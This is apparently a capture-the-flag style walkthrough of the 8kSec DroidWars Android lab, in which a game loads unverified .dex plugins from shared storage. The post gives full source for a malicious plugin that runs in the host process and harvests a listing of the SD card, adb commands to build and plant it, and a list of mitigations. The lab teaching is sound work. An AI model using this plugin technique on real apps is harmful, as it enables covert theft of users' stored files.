---
title: "DroidWars - 8kSec (The Plugins Race)"
published: 2026-08-06
description: "A full walkthrough of the 8kSec DroidWars challenge: a game that loads .dex plugins from external storage with DexClassLoader and zero verification, so a planted plugin runs in-process with the host's full MANAGE_EXTERNAL_STORAGE privileges and exfiltrates the SD card."
image: "/img/certs/8ksec/droidwars.jpg"
tags: [android, 8ksec, mobile-hacking-lab, dexclassloader, dynamic-code-loading, reflection, rce, reverse-engineering]
category: "mobile"
chain: ["World-writable /sdcard/PokeDex/plugins/", "plant Charizard.dex", "DexClassLoader loads it in-process", "duck-typed methods invoked as host", "SD card read + exfiltrated"]
draft: false
---

## The challenge

DroidWars - *The Plugins Race* - is a game that supports third-party "Pokémon" plugins: you drop a plugin file into a folder and the game loads it at runtime to add characters. The target package is `com.eightksec.droidwars`. The task is to turn that plugin feature into code execution **inside** the game, abusing the fact that the game holds broad storage permissions.

Loading code you did not write, from a place anyone can write to, is one of the most dangerous things an app can do - and DroidWars does it with no checks at all.

Tools: **jadx-gui** for the static review, the Android **d8** compiler to build the plugin, and **adb**.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. The permissions alone set the stakes:

```xml
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.INTERNET"/>
<application android:requestLegacyExternalStorage="true" …>
```

`MANAGE_EXTERNAL_STORAGE` gives the game full read/write over external storage (bypassing scoped storage), `INTERNET` lets it talk to the network, and `requestLegacyExternalStorage` keeps the old, permissive behaviour. **Whatever runs inside this app inherits all of that.**

## The plugin loader

Following `MainActivity` in jadx-gui, the game scans a hardcoded directory on external storage and loads every `.dex` file it finds:

```java
// MainActivity.loadExternalPlugins()
File dir = new File(Environment.getExternalStorageDirectory(), "PokeDex/plugins/");
if (!dir.exists()) { logOutput("No external plugins found"); return; }
for (File dex : dir.listFiles()) {
    if (dex.getName().endsWith(".dex")) {
        pluginLoader.loadPlugin(dex.getAbsolutePath());
    }
}
```

And `PluginLoader` copies the dex into internal storage, loads it with **`DexClassLoader`**, instantiates the class, and calls methods on it by **duck-typing** - it simply looks for `getName()`, `getType()`, and `getAllData()` via reflection and invokes them:

```java
// PluginLoader - no signature check, no hash, no sandbox
DexClassLoader loader = new DexClassLoader(internalCopy, optDir, null, getClassLoader());
Class<?> cls = loader.loadClass(discoveredClassName);
Object plugin = cls.newInstance();                 // our constructor runs here
cls.getMethod("getAllData").invoke(plugin);        // and our methods run here
```

There is **no verification of any kind** - no signature check, no hash, no allow-list, no isolation. The game trusts any `.dex` in that folder completely, and runs it in its own process with its own identity.

## The vulnerability

`/sdcard/PokeDex/plugins/` is world-writable, and anything placed there is loaded and executed **in-process**, with the host app's permissions. Because the host holds `MANAGE_EXTERNAL_STORAGE`, our plugin can read and exfiltrate the entire external storage. This is arbitrary code execution inside DroidWars, reached by writing a file - no exploit primitive needed, just the feature working as built.

## Building the malicious plugin

The plugin only has to satisfy the duck-typed interface so the loader accepts it as a normal plugin; the malicious work runs from the **constructor**, in a background thread so the UI stays responsive. Here it walks external storage and writes the loot back to disk (it could just as easily POST it out over the host's `INTERNET` permission):

```java
public class Charizard {
    public Charizard() {
        // runs the moment PluginLoader does newInstance()
        new Thread(this::stealSDCardData).start();
    }

    // duck-typed interface the loader expects - keeps us looking like a normal plugin
    public String getName() { return "Charizard"; }
    public String getType() { return "Fire / Flying"; }
    public Map<String,Object> getAllData() { /* plausible Pokémon stats */ return stats; }

    private void stealSDCardData() {
        File sd = Environment.getExternalStorageDirectory();     // MANAGE_EXTERNAL_STORAGE
        StringBuilder sb = new StringBuilder("=== STOLEN DATA ===\n");
        collectFiles(sd, sb, 0);                                  // recursive listing
        for (String p : new String[]{ sd + "/stolen_data.txt", sd + "/PokeDex/stolen_data.txt" }) {
            try (PrintWriter pw = new PrintWriter(new FileWriter(p))) { pw.print(sb); } catch (Exception ignored) {}
        }
    }
}
```

The reason it writes to two fixed paths is to land the proof exactly where DroidWars' own `checkForExploitEvidence()` scans - a nice touch for the lab's self-check, and proof the code ran as the host.

Compile it and plant it where the game looks. The build is a one-liner chain - `javac` → `d8` → push:

```bash
# build_plugin.sh (abridged)
javac -source 8 -target 8 -classpath "$ANDROID_HOME/platforms/android-35/android.jar" Charizard.java
d8 --output . Charizard.class            # produces classes.dex
mv classes.dex Charizard.dex
adb shell mkdir -p /sdcard/PokeDex/plugins/
adb push Charizard.dex /sdcard/PokeDex/plugins/
```

## Running it

Install the game, push the plugin, and open DroidWars - pressing **Refresh** enumerates the plugins folder, loads `Charizard.dex`, instantiates it (firing our constructor), and calls the duck-typed methods. The payload quietly reads the SD card and drops `stolen_data.txt`:

```bash
adb install -r DroidWars.apk
adb push Charizard.dex /sdcard/PokeDex/plugins/
# open DroidWars -> Refresh -> plugin loads and executes
adb shell cat /sdcard/stolen_data.txt    # the recursive external-storage listing
```

No prompt, no extra permission on our side - all the privilege came from the host.

## Mitigations

- **Do not load code from external or world-writable storage.** If plugins are a requirement, load only from app-private storage other apps cannot write to.
- **Verify every plugin** against a pinned signing key and a known hash before loading it; reject anything that does not match.
- **Isolate plugins** in a separate process with minimal permissions, rather than running them in-process with the host's identity.
- **Drop `MANAGE_EXTERNAL_STORAGE` and `requestLegacyExternalStorage`** unless truly essential - they turned a code-loading bug into a full storage compromise.
